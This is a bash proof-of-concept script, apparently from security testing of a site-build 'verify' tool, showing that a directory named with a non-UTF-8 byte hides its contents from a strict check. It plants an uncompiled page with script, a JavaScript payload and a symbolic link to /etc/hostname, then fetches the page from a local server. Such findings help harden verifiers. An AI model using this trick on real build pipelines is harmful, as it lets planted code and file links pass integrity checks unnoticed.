#!/bin/bash
# BYPASS. A directory in the output whose name is not valid UTF-8 (one byte 0xFF) is invisible to verify, with
# everything in it: a page nobody compiled, a script, a symbolic link out of the directory. verify --profile strict
# exits 0. .NET decodes the name to U+FFFD and cannot open the directory again under that name, so
# Directory.GetFiles(..., AllDirectories) (unaccounted, foreign/pagesIn) skips it and Files.entries does not
# descend (Directory.Exists is false for the decoded name; the entry is not a link either).
# A file with such a name directly in the output IS refused; only what lies below such a directory is missed.
. /tmp/claude-0/s/439161133636/scratchpad/trials/d8/env.sh
for round in 1 2; do
fresh findings/BYPASS-non-utf8-directory/w >/dev/null; comp example.forma 2>&1 | tail -1
python3 -I - <<'PY'
import os
d=b"out/\xff"
os.mkdir(d)
open(d+b"/evil.html","wb").write(b"<!doctype html><title>not compiled</title><script>document.title='ran'</script><h1>Planted page</h1>")
open(d+b"/payload.js","wb").write(b"alert(1)")
os.mkdir(d+b"/deeper"); open(d+b"/deeper/index.html","wb").write(b"<h1>also planted</h1>")
os.symlink(b"/etc/hostname", d+b"/link-out")
PY
ver 2>&1 | tail -2
echo "round $round: what the verified directory holds:"; find out | sort | cat -v | sed 's/^/   /'
done
# What a static server makes of it (python's http.server on 127.0.0.1, started and stopped here).
cd out; python3 -I -u -m http.server 0 --bind 127.0.0.1 > ../srv.log 2>&1 & srv=$!; sleep 1.5
port=$(grep -o 'port [0-9]*' ../srv.log | head -1 | cut -d' ' -f2)
echo "GET /%ED%B3%BF/evil.html (the link python's own directory listing gives) -> $(curl -s --noproxy '*' -o /dev/null -w '%{http_code}' http://127.0.0.1:$port/%ED%B3%BF/evil.html) : $(curl -s --noproxy '*' http://127.0.0.1:$port/%ED%B3%BF/evil.html | cut -c1-70)"
kill $srv
